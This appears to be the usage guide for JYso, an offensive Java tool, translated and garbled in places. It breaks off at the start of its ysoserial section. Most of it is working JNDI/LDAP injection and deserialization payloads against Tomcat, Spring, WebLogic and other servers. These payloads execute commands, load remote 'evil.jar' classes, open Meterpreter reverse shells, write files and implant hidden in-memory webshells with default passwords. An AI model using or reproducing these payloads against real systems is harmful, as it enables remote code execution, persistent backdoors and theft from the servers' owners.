# 1 JNDIExploit Usage

```All usage examples, using Yakit's FUZZ syntax```

Use ```java -jar JYso-[version].jar --jndi -h``` to see a description of the parameters, where ``--ip`` is mandatory.

```
Usage: java -jar JYso-[version].jar --jndi [options]
  Options:
  * -i,  --ip       Local ip address  (default: 0.0.0.0)
    -rP, --rmiPort  rmi bind port (default: 1099)
    -lP, --ldapPort Ldap bind port (default: 1389)
    -hP, --httpPort Http bind port (default: 3456)
    -g,  --gadgets  Show gadgets (default: false)
    -c,  --command  RMI this command
    -h,  --help     Show this help
    -ak  --AESkey   AES+BAse64 decryption of routes
    -u   --user     ldap bound account
    -p   --PASSWD   ldap binding password
    --jndi          start JNDImode
```

+ General startup example
```
  java -jar JYso-[version].jar --jndi -i 127.0.0.1
```

+ If you need account password authentication
```shell
java -jar JYso-[version].jar --jndi -i 127.0.0.1 -u "dc=ex" -p "123456"
```

+ For very long requests like BCEL, you can take parameters from http to reduce the request length

Send http request parameters first, then send jndi payload
```
${jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp}
```

```shell
http://127.0.0.1:3456/setPathAlias?a=whoami
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230705100008.png)

+ Encrypted backtracking of routes, AESkey needs to be added at startup.
```
java -jar JYso-2.6.jar --jndi -i 127.0.0.1 -ak 3yWm2mOpXudIPTqM
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230704215102.png)

<details>
  <summary>JAVA code used for encryption</summary>

```java
import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.nio.charset.StandardCharsets;
import java.util.Base64;

public class Main {
    private static final String ALGORITHM      = "AES";
    private static final String TRANSFORMATION = "AES/CBC/PKCS5Padding";
    private static final int    KEY_SIZE       = 16; // 128 bits

    public static String encodeBase64(String text) {
        byte[] encodedBytes = Base64.getEncoder().encode(text.getBytes());
        return new String(encodedBytes);
    }

    public static String encrypt(String plaintext, String key) throws Exception {
        byte[] ivBytes  = generateIV();
        byte[] keyBytes = getKeyBytes(key);

        SecretKeySpec   secretKeySpec = new SecretKeySpec(keyBytes, ALGORITHM);
        IvParameterSpec ivSpec        = new IvParameterSpec(ivBytes);

        Cipher cipher = Cipher.getInstance(TRANSFORMATION);
        cipher.init(Cipher.ENCRYPT_MODE, secretKeySpec, ivSpec);

        byte[] encryptedBytes = cipher.doFinal(plaintext.getBytes(StandardCharsets.UTF_8));
        byte[] combinedBytes  = new byte[ivBytes.length + encryptedBytes.length];
        System.arraycopy(ivBytes, 0, combinedBytes, 0, ivBytes.length);
        System.arraycopy(encryptedBytes, 0, combinedBytes, ivBytes.length, encryptedBytes.length);

        return Base64.getEncoder().encodeToString(combinedBytes);
    }

    private static byte[] generateIV() {
        byte[] ivBytes = new byte[KEY_SIZE];
        // Generate random IV bytes
        // Replace with a secure random generator if possible
        for (int i = 0; i < ivBytes.length; i++) {
            ivBytes[i] = (byte) (Math.random() * 256);
        }
        return ivBytes;
    }

    private static byte[] getKeyBytes(String key) {
        byte[] keyBytes      = new byte[KEY_SIZE];
        byte[] passwordBytes = key.getBytes(StandardCharsets.UTF_8);
        System.arraycopy(passwordBytes, 0, keyBytes, 0, Math.min(passwordBytes.length, keyBytes.length));
        return keyBytes;
    }
    public static void main(String[] args) {
        try {
            String plaintext = "Deserialization/CommonsCollections6/command/Base64/d2hvYW1p";
            String key = "3yWm2mOpXudIPTqM";

            String ciphertext = encrypt(plaintext, key);
            String encodedText = encodeBase64(ciphertext);
            System.out.println("Base64 Encoded Text: " + encodedText);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

</details>

+ For the case where the routing is completely uncontrollable, getting from the http
```shell
${jndi:ldap://127.0.0.1:1389/}
```

```shell
http://127.0.0.1:3456/setRoute?a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p
```

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230706103914.png)

* All currently supported ``Echo``s are
    * ```Bypass``: Used for rmi local factory class loading, passing commands to be executed by adding a custom ``header`` ``cmd: whoami``.
    * ```TomcatEcho``: Used for displaying the result of command execution when the middleware is ```Tomcat``, pass the command you want to execute by adding a custom ``header`` ``cmd: whoami``.
      by adding a customized ``header`` that passes the command you want to execute
    * ```SpringEcho```: Used to display the result of command execution when the framework is ```SpringMVC/SpringBoot```.
      When the framework is ``SpringMVC/SpringBoot``, pass the command to be executed by adding a custom ``header`` ``cmd: whoami``.
    * ```JbossEcho``: Jboss command execution echo, pass the command you want to execute by adding custom ``header`` ``cmd: whoami``.
    * ```WeblogicEcho``: weblogic command execution echo, pass the command you want to execute by adding a custom ``header`` ``cmd: whoami``.
    * ```WebsphereEcho``: websphere command execution echo, pass the command you want to execute by adding a custom ``header`` ``cmd: whoami``.
    * ```ResinEcho``: Resin command execution echo, pass the command you want to execute by adding custom ``header`` ``cmd: whoami``.
    * ```JettyEcho``: Jetty 7,8,9 command execution callback, pass the command you want to execute by adding custom ``header`` ``cmd: whoami``.
    * ```WindowsEcho``: Windows command execution echo, only whoami is executed.
    * ```Struts2Echo``: Struts2 command execution echo, pass the command you want to execute by adding custom ``header`` ``cmd: whoami``.
    * ```LinuxEcho1``: Linux command execution echo, only the id is executed.
        + The principle is to iterate through all socket-related fd files in the fd directory of the current process and output the results; + ``LinuxEcho1``: Linux command execution echo, only the id is executed.
        + Defects: 1. affects all users accessing the site at the same point in time (will also see the results of the customized fallback); 2. may crash the application around 8 times.
    * ```LinuxEcho2``: Linux command execution echo, only the id is executed.
        + Principle: Determine the only correct fd file by delaying it, etc.; ``LinuxEcho2``: Linux command executes display back, only the id is executed.
        + does not affect other users accessing the site and does not cause the application to crash;.
    * ```AllEcho``: auto-select command execution callback, pass the command you want to execute by adding a custom ``header`` ``cmd: whoami``.
    * ```command``: for executing commands, supports Base64 encoding of commands if they have special characters.

+ Example of direct command execution:
```
{{url
  (${jndi:ldap://0.0.0.0:1389/TomcatBypass/command/Base64/{{base64
      (ping xxx.dnstunnel.run)
  }}})
}}
```    

+ Echo Example:
```
{{url
    (${jndi:ldap://0.0.0.0:1389/TomcatBypass/TomcatEcho})
}}

{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/TomcatEcho})
}}
```

Rendering:

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230627112538.png)

- Support for tomcatBypass routing directly online msf:

```
  使用msf的java/meterpreter/reverse_tcp开启监听
  ldap://127.0.0.1:1389/TomcatBypass/Meterpreter/msf/[msfip]/[msfport]
```

---

## 1.1 🦄Memory Horse

Two ways to add:

- Supports referencing remote class loading method of typing (Basic routing).
- Support for local factory class loading method of input (TomcatBypass route).

Usage Notes:
Defaults to IceScorpionHorse if you do not specify a type.

- t Select the type of memory horse.
    - Defaults to IceScorpion without specifying a type
    - bx: IceScorpion Memory Horse, ````key: nu1ryyds```, ```Referer: https://nu1r.cn/```
    - gz: Godzilla memory horse, ```pass: nu1r```, ```Referer: https://nu1r.cn/```
    - gzraw: Godzilla raw type memory horse, ```pass: nu1r```, ```Referer: https://nu1r.cn/```
    - cmd: cmd command flashback memory horse
    - sou5: suo5 tunnel horse
- a: whether or not it inherits the malicious class AbstractTranslet
- o: Use reflection to bypass
- w: Write using Agent under Windows
- l: Write using Agent under Linux
- u: path to which the memory horse is bound, default [/qi4l].
- pw: password of the memory horse, default [p@ssw0rd].
- r: Memory horse Referer check,default [https://nu1r.cn/]
- h: hide memory shell by writing a file to $JAVA_HOME, currently only supported by SpringControllerMS
- ht: hide memory shell, input 1:write /jre/lib/charsets.jar 2:write /jre/classes/

+ Example of memory horse usage:

```go
// parameterization
{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/tomcatfilterjmx/shell/-u path223 -pw 123456 -r tth.cn})
}}
// Default loading
{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/tomcatfilterjmx/shell})
}}
```

Memory Horse Description:

* ```SpringInterceptor``: Implants a Spring Interceptor type of memory horse into the system.
* ```SpringController``: Injects a Spring Controller type of memory horse into the system.
* ```JettyFilter``: implants a Jetty Filter-type memory horse into the system using JMX MBeans.
* ```JettyServlet``: Implants a Jetty Servlet-type memory horse into the system using JMX MBeans.
* ```JBossFilter``: Implants a JBoss/Wildfly Filter-type in-memory horse into the system via global context.
* ```JBossServlet``: Implants a JBoss/Wildfly Servlet-type in-memory horse into the system via global context.
* ```resinFilterTh``: Gets the Resin Filter-type in-memory horse implanted in the system in the specified context via a threaded class loader.
* ```resinServletTh``: Gets the Resin Servlet in-memory horse implanted in a given context via a threaded class loader.
* ```WebsphereMemshell``: Used to implant the ``Websphere Memory Shell``, supports the ``Behinder shell`` and the ``Basic cmd shell``.
* ```tomcatFilterJmx``: Utilizes JMX MBeans to plant Tomcat Filter-type memory horses into the system.
* ```tomcatFilterTh``: Implants a Tomcat Filter-type memory horse into the system by obtaining the specified context from a threaded class loader.
* ```TomcatListenerJmx``: Implants a Tomcat Listener-type memory horse into the system using JMX MBeans.
* ```TomcatListenerTh``: Implants a Tomcat Listener-type in-memory horse into the system by obtaining the specified context from a threaded class loader.
* ```TomcatServletJmx``: Inserts a Tomcat Servlet-type in-memory horse into the system using JMX MBeans.
* ```TomcatServletTh``: Inserts a Tomcat Servlet-type in-memory horse into the system by obtaining the specified context from a threaded class loader.
* ```WSFilter``: ``CMD`` command echo WebSocket memory horse, ``cmd command echo``.
* ```TomcatExecutor`` : Executor memory horse, `cmd` command echo.
* ```TomcatUpgrade`` : TomcatUpgrade in-memory horse, `cmd command echo` * ```Strutsuts.com/Struts.com/Struts.com/Struts.com
* ```Struts2ActionMS``: Action type memory horse
* ```cmsMSBYNC``: WebSocket horse that bypasses Nginx, CDN proxy restrictions, path `/x`.
* ```proxyMSBYNC``: WebSocket horse that bypasses Nginx, CDN proxy restrictions, path `/x`.
* ```WsResin``: WebSocket horse adapted to Resin, with `Upgrade: websocket` in the request header.
* ```MsTSJser``: WebSocket horse adapted for Tomcat, Spring, Jetty, path `/cmd`.
* ```MsTSJproxy``: WebSocket horse adapted to Tomcat, Spring, Jetty, path `/proxy``.
* ```WsWeblogic``: WebSocket horse adapted to Weblogic, path `/path`.
* ```WSWebsphereProxy``: WebSocket horse adapted for Websphere, path `/path`.

---

## 1.2 👻 Expansion of BeanShell1 and Clojure Utilization Chains

For `BeanShell1` and `Clojure`, there are two leaky utilization chains based on scripting language parsing.

This project extends these two chains with a variety of utilization methods other than Runtime execution commands, as follows:

The content after `Base64/` needs to be base64 encoded.

TS : Thread Sleep - Checks for deserialization vulnerabilities by means of Thread.sleep(), using the command TS-10.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (TS-10)
    }}})
}}
```

RC : Remote Call - via URLClassLoader.loadClass()
to call the remote malicious class and initialize it, use the command: RC-http://xxxx.com/evil.jar#EvilClass

Replace the JAR package generated by CS or MSF to complete the one-click online.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (RC-http://xxxx.com/evil.jar#EvilClass)
    }}})
}}
```

WF : Write File - Write to a file via FileOutputStream.write(), use command: WF-/tmp/shell#123

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (WF-/tmp/shell#123)
    }}})
}}
```

Other: Normal Command Execution - Execute system commands via ProcessBuilder().start() with the command whoami

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (whoami)
    }}})
}}
```

---

## 1.3 🐗 Use of C3P04

* Load Jar package remotely
    * C3P04 'remoteJar-http://1.1.1.1.com/1.jar'
* Write Jar package to server and load it (out of network)
    * C3P04 'writeJar-/tmp/evil.jar:. /yaml.jar'
    * C3P04 'localJar-. /yaml.jar'
* C3P0 Secondary deserialization
    * C3P04 'c3p0Double-/usr/CC6.ser'

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/C3P04/command/Base64/{{base64
        ([base64_encoded_cmd])
    }}})
}}
```

---

## 1.4 🐅SignedObject Secondary Deserialization Gadgets

Used for bypassing certain scenarios (e.g. TemplatesImpl blacklisting, CC countless arrays plus blacklisting often seen in CTF, etc.)

The utilization chain needs to call the getObject method of the SignedObject, so it needs a trigger that can call any method, or a getter method of a specified class;

There are several common invocation chains available, as follows:

1. InvokerTransformer calls arbitrary methods (CC dependency)
2. BeanComparator calls a getter method (CB dependency)
3. BasicPropertyAccessor$BasicGetter call getter method (depends on Hibernate)
4. ToStringBean calls all getter methods (depends on Rome)
5. MethodInvokeTypeProvider reflectively invoke any method (depends on spring-core)
6. MemberBox Reflection calls any method (dependency on rhino)

* `cc`, `cc4`, `cb`, `hibernate`, `rome`, `rhino`, `spring`.

* Utilization method:
* SignedObjectPayload -> 'CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000' The last two parameters are the type of deserialization

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/SignedObject/command/Base64/{{base64
        (CC:commonscollections6:{{base64
            (open -a Calculator.app)
        }}1::10000)
    }}})
}}
```

---

## 1.5 🕷️Deserialization routing

| Gadget                                      | 依赖                                                                                                                                                                                                                                                                         | ps            |
|:--------------------------------------------|:---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|---------------|
| AspectJWeaver                               | aspectjweaver:1.9.2<br/>commons-collections:3.2.2                                                                                                                                                                                                                          |               |
| AspectJWeaver2                              | org.aspectj:aspectjweaver:1.9.2<br/>commons-collections:commons-collections:3.2.2                                                                                                                                                                                          |               |
| BeanShell1                                  | org.beanshell:bsh:2.0b5                                                                                                                                                                                                                                                    |               |
| C3P0                                        | com.mchange:c3p0:0.9.5.2<br/>mchange-commons-java:0.2.11                                                                                                                                                                                                                   |               |
| C3P02                                       | com.mchange:c3p0:0.9.5.2<br/>com.mchange:mchange-commons-java:0.2.11<br/>org.apache:tomcat:8.5.35                                                                                                                                                                          |               |
| C3P03                                       | com.mchange:c3p0:0.9.5.2<br/>com.mchange:mchange-commons-java:0.2.11<br/>org.apache:tomcat:8.5.35<br/>org.codehaus.groovy:groovy:2.3.9                                                                                                                                     |               |
| C3P04                                       | com.mchange:c3p0:0.9.5.2<br/>com.mchange:mchange-commons-java:0.2.11<br/>org.apache:tomcat:8.5.35<br/>org.yaml:snakeyaml:1.30                                                                                                                                              |               |
| C3P092                                      | com.mchange:c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8<br/>com.mchange:mchange-commons-java:0.2.11                                                                                                                                                                               |               |
| Click1                                      | org.apache.click:click-nodeps:2.3.0<br/>javax.servlet:javax.servlet-api:3.1.0                                                                                                                                                                                              |               |
| Clojure                                     | org.clojure:clojure:1.8.0                                                                                                                                                                                                                                                  |               |
| CommonsBeanutils1                           | commons-beanutils:commons-beanutils:1.9.2<br/>commons-collections:commons-collections:3.1<br/>commons-logging:commons-logging:1.2                                                                                                                                          |               |
| CommonsBeanutils1Jdbc                       |                                                                                                                                                                                                                                                                            | 高版本Bypass     |
| CommonsBeanutils2                           | commons-beanutils:commons-beanutils:1.9.2                                                                                                                                                                                                                                  | 可打shiro       |
| CommonsBeanutils2Jdbc                       |                                                                                                                                                                                                                                                                            | 高版本Bypass     |
| CommonsBeanutils2NOCC                       | commons-beanutils:commons-beanutils:1.8.3<br/>commons-logging:commons-logging:1.2                                                                                                                                                                                          |               |
| CommonsBeanutils1183NOCC                    | commons-beanutils:commons-beanutils:1.8.3                                                                                                                                                                                                                                  |               |
| CommonsBeanutilsAttrCompare                 | commons-beanutils:commons-beanutils:1.9.2                                                                                                                                                                                                                                  |               |
| CommonsBeanutilsAttrCompare183              | commons-beanutils:commons-beanutils:1.8.3                                                                                                                                                                                                                                  |               |
| CommonsBeanutilsObjectToStringComparator    | "commons-beanutils:commons-beanutils:1.9.2 org.apache.commons:commons-lang3:3.10"                                                                                                                                                                                          |               |
| CommonsBeanutilsObjectToStringComparator183 | "commons-beanutils:commons-beanutils:1.8.3"                                                                                                                                                                                                                                |               |
| CommonsBeanutilsPropertySource              | "commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1"                                                                                                                                                                                     |               |
| CommonsBeanutilsPropertySource183           | "commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1"                                                                                                                                                                                     |               |
| CommonsCollections1                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections2                         | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollections3                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections4                         | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollections5                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections6                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections7                         | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                |               |
| CommonsCollections8                         | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollections9                         | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollections10                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollections11                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollections12                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollectionsK1                        | commons-collections:commons-collections:3.2.1                                                                                                                                                                                                                              |               |
| CommonsCollectionsK2                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                |               |
| CommonsCollectionsK3                        | commons-collections:commons-collections:3.1                                                                                                                                                                                                                                | CC6简化的写法      |
| CommonsCollectionsK4                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                | CC6简化的写法的4.0版 |
| CommonsCollectionsK5                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                | CC7的4.0版      |
| CommonsCollectionsK6                        | org.apache.commons:commons-collections4:4.0                                                                                                                                                                                                                                | CC11的4.0版     |
| Fastjson1                                   | Fastjosn 1.2.48                                                                                                                                                                                                                                                            |               |
| Fastjson2                                   | Fastjosn 2+                                                                                                                                                                                                                                                                |               |
| Groovy1                                     | org.codehaus.groovy:groovy:2.3.9                                                                                                                                                                                                                                           |               |
| Hibernate1                                  | org.hibernate:hibernate-core:5.0.7.Final<br/>org.hibernate:hibernate-core:4.3.11.Final                                                                                                                                                                                     |               |
| Hibernate2                                  | org.hibernate:hibernate-core:5.0.7.Final<br/>org.hibernate:hibernate-core:4.3.11.Final                                                                                                                                                                                     |               |
| Jackson                                     |                                                                                                                                                                                                                                                                            |               |
| JavassistWeld1                              | javassist:javassist:3.12.1.GA<br/>org.jboss.weld:weld-core:1.1.33.Final<br/>javax.interceptor:javax.interceptor-api:3.1<br/>javax.enterprise:cdi-api:1.0-SP1<br/>org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Final<br/>org.slf4j:slf4j-api:1.7.21                    |               |
| JBossInterceptors1                          | javassist:javassist:3.12.1.GA<br/>org.jboss.interceptor:jboss-interceptor-core:2.0.0.Final<br/>javax.enterprise:cdi-api:1.0-SP1<br/>javax.interceptor:javax.interceptor-api:3.1<br/>org.slf4j:slf4j-api:1.7.21<br/>org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Final |               |
| Jdk7u21                                     | -                                                                                                                                                                                                                                                                          |               |
| Jdk7u21variant                              | -                                                                                                                                                                                                                                                                          |               |
| JRE8u20                                     |                                                                                                                                                                                                                                                                            |               |
| JRE8u20_2                                   |                                                                                                                                                                                                                                                                            |               |
| JRMPClient                                  |                                                                                                                                                                                                                                                                            |               |
| JRMPClient_Activator                        |                                                                                                                                                                                                                                                                            |               |
| JRMPClient_Obj                              |                                                                                                                                                                                                                                                                            |               |
| JRMPListener                                |                                                                                                                                                                                                                                                                            |               |
| JSON1                                       | net.sf.json-lib:json-lib:jar:jdk15:2.4<br/>org.springframework:spring-aop:4.1.4.RELEASE                                                                                                                                                                                    |               |
| Jython1                                     | org.python:jython-standalone:2.5.2                                                                                                                                                                                                                                         |               |
| MozillaRhino1                               | rhino:js:1.7R2                                                                                                                                                                                                                                                             |               |
| MozillaRhino2                               | rhino:js:1.7R2                                                                                                                                                                                                                                                             |               |
| Myfaces1                                    | -                                                                                                                                                                                                                                                                          |               |
| Myfaces2                                    | -                                                                                                                                                                                                                                                                          |               |
| RenderedImage                               | javax.media:jai-codec-1.1.3                                                                                                                                                                                                                                                |               |
| ROME                                        | rome:rome:1.0                                                                                                                                                                                                                                                              |               |
| ROME2                                       | rome:rome:1.0<br/>JDK 8+                                                                                                                                                                                                                                                   |               |
| Spring1                                     | org.springframework:spring-core:4.1.4.RELEASE<br/>org.springframework:spring-beans:4.1.4.RELEASE                                                                                                                                                                           |               |
| Spring2                                     | org.springframework:spring-core:4.1.4.RELEASE<br/>org.springframework:spring-aop:4.1.4.RELEASE<br/>aopalliance:aopalliance:1.0<br/>commons-logging:commons-logging:1.2                                                                                                     |               |
| Spring3                                     | org.springframework:spring-tx:5.2.3.RELEASE<br/>org.springframework:spring-context:5.2.3.RELEASE<br/>javax.transaction:javax.transaction-api:1.2                                                                                                                           |               |
| Vaadin1                                     | com.vaadin:vaadin-server:7.7.14<br/>com.vaadin:vaadin-shared:7.7.14                                                                                                                                                                                                        |               |
| Wicket1                                     | org.apache.wicket:wicket-util:6.23.0<br/>org.slf4j:slf4j-api:1.6.4                                                                                                                                                                                                         |               |

- a: whether the malicious class inherits AbstractTranslet
- o: use reflection to bypass
  ~~- j: use ObjectInputStream/ObjectOutputStream to construct serialized streams ~~ (this constructed stream has a bug, still thinking about fixing it)
- If you need parameter, add # parameter after the command.

* Example of usage:

```
{{url
  (${jndi:ldap://0.0.0.0:1389/Deserialization/[GadgetType]/command/Base64/{{base64
      (base64_encoded_cmd#-a -o)
  }}})
}}
 ```

* rendering

![](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdownimage.png)

---
For Gadget:

- CommonsCollections1
- CommonsCollections5
- CommonsCollections6
- CommonsCollectionsK3
- CommonsCollectionsK4
- CommonsCollections7
- commonscollectionsK5
- CommonsCollections9

* Implemented using the `Transformer[]` array.

Expanding it to include a variety of exploits other than Runtime execution commands, as follows:

TS : Thread Sleep - Checks for deserialization vulnerabilities by means of Thread.sleep(), using the command: TS-10

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (TS-10)
    }}})
}}
```

RC : Remote Call - via URLClassLoader.loadClass()
to call the remote malicious class and initialize it, use the command: RC-http://xxxx.com/evil.jar#EvilClass

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (RC-http://xxxx.com/evil.jar#EvilClass)
    }}})
}}
```

WF : Write File - Write file via FileOutputStream.write(), use command: WF-/tmp/shell#d2hvYW1p

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (WF-/tmp/shell#d2hvYW1p)
    }}})
}}
```

PB: ProcessBuilder executes system commands via ProcessBuilder.start(), using the command ```PB-lin-d2hvYW1p``` / ``PB-win-d2hvYW1p```.
Execute the commands on different operating systems

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (PB-lin-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==)
    }}})
}}
```

SE: ScriptEngine - parses JS code to invoke Runtime execution commands via ScriptEngineManager.getEngineByName('js').eval(), using the commands
SE-d2hvYW1

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (SE-d2hvYW1)
    }}})
}}
```

DL : DNS LOG - triggers DNS resolution via InetAddress.getAllByName(), use the command DL-xxxdnslog.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (DL-xxxdnslog.cn)
    }}})
}}
```

HL : HTTP LOG - Trigger HTTP LOG by URL.getContent(), use command HL-http://xxx.com

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (HL-http://xxx.com)
    }}})
}}
```

BC: BCEL Classloader - via . .bcel... .ClassLoader.loadClass().newInstance() to load BCEL class bytecode, use command BC-$BCEL$xxx

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (BC-$BCEL$xxx)
    }}})
}}
```

Other: Normal Command Execution - Execute system commands via Runtime.getRuntime().exec() using the command whoami

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (whoami)
    }}})
}}
```

## 1.6 🐣 Other Utilization Chain Expansion

In addition to the above, the `TemplatesImpl` class is used to implement the utilization chain.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections3/command/Base64/{{base64
        (whoami)
    }}})
}}
```

## 1.7 🐮 Arbitrary custom code

For chains that are implemented using the `TemplatesImpl` class, this method can be used

If you don't want to use the malicious logic provided in this project and don't want to execute commands, you can do so in the form of custom code, which will be loaded and instantiated on the target server via the `ClassLoader` class.
which will be loaded and instantiated on the target server via `ClassLoader`. The command starts with `LF#` followed by the absolute path to the bytecode file of the specified custom class.

Example:

**class class file absolute path**

```
{{url
  (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections3/command/Base64/{{base64
      (LF#/tmp/evil.class-org)
  }}})
}}
```

## 1.8 🦜 Utilizing chain probing

Referring to kezibei master's URLDNS project, in practice, there may be several situations that cause problems as follows:

+ Encountering a blacklist during deserialization may cause the dnslog of the later class to not come out;
+ Deserialization process may not work due to various error reports.

Therefore, we still provide all/common/specified class detection methods:

+ all: detect all classes;
+ common: detect CommonsBeanutils2/C3P0/AspectJWeaver/bsh/winlinux which are not always in the blacklist;
+ specified class: use the keyword CommonsCollections24:xxxx.dns.log in the corresponding chain.

```
{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/URLDNS/command/Base64/{{base64
        (all:xxxxxx.dns.log)
    }}})
}}
```

| DNSLOG 关键字                                  | 对应链                     | 关键类                                                                                                                                                                               | 备注                                                                                 |
|---------------------------------------------|-------------------------|-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------|
| cc31or321<br />cc322                        | CommonsCollections13567 | org.apache.commons.collections.functors.ChainedTransformer<br />org.apache.commons.collections.ExtendedProperties$1                                                               | CommonsCollections1/3/5/6/7<br />需要<=3.2.1版本                                       |
| cc40<br />cc41                              | CommonsCollections24    | org.apache.commons.collections4.functors.ChainedTransformer<br />org.apache.commons.collections4.FluentIterable                                                                   | CommonsCollections2/4链<br />需要4-4.0版本                                              |
| cb17<br />cb18x<br />cb19x                  | CommonsBeanutils2       | org.apache.commons.beanutils.MappedPropertyDescriptor\$1<br />org.apache.commons.beanutils.DynaBeanMapDecorator\$MapEntry<br />org.apache.commons.beanutils.BeanIntrospectionData | 1.7x-1.8x为-3490850999041592962<br />1.9x为-2044202215314119608                      |
| c3p092x<br />c3p095x                        | C3P0                    | com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase<br />com.mchange.v2.c3p0.test.AlwaysFailDataSource                                                                              | 0.9.2pre2-0.9.5pre8为7387108436934414104<br />0.9.5pre9-0.9.5.5为7387108436934414104 |
| ajw                                         | AspectJWeaver           | org.aspectj.weaver.tools.cache.SimpleCache                                                                                                                                        | AspectJWeaver,需要cc31                                                               |
| bsh20b4<br />bsh20b5<br />bsh20b6           | bsh                     | bsh.CollectionManager\$1<br />bsh.engine.BshScriptEngine<br />bsh.collection.CollectionIterator\$1                                                                                | 2.0b4为4949939576606791809<br />2.0b5为4041428789013517368<br />2.0.b6无法反序列化         |
| groovy1702311<br />groovy24x<br />groovy244 | Groovy                  | org.codehaus.groovy.reflection.ClassInfo\$ClassInfoSet<br />groovy.lang.Tuple2<br />org.codehaus.groovy.runtime.dgm\$1170                                                         | 2.4.x为-8137949907733646644<br />2.3.x为1228988487386910280                          |
| becl                                        | Becl                    | com.sun.org.apache.bcel.internal.util.ClassLoader                                                                                                                                 | JDK<8u251                                                                          |
| Jdk7u21                                     | Jdk7u21                 | com.sun.corba.se.impl.orbutil.ORBClassLoader                                                                                                                                      | JDK<=7u21                                                                          |
| JRE8u20                                     | JRE8u20                 | javax.swing.plaf.metal.MetalFileChooserUI\$DirectoryComboBoxModel\$1                                                                                                              | 7u25<=JDK<=8u20<br />这个检测不完美,8u25版本以及JDK<=7u21会误报<br />可综合Jdk7u21来看                |
| linux<br />windows                          | winlinux                | sun.awt.X11.AwtGraphicsConfigData<br />sun.awt.windows.WButtonPeer                                                                                                                | windows/linux版本判断                                                                  |
|                                             | all                     |                                                                                                                                                                                   | 全部检测                                                                               |


* rendering

! [](https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230821090740.png)

---

# 2 ysoserial usage

The project supports the utilization of chain displays:

```text
[root]#~  Shout Out to Yzmm / Shxjia / Y4er / N1nty / C0ny1 / Phith0n / Kezibei
[root]#~  AND OF COURSE TO THE All MIGHTY @frohoff
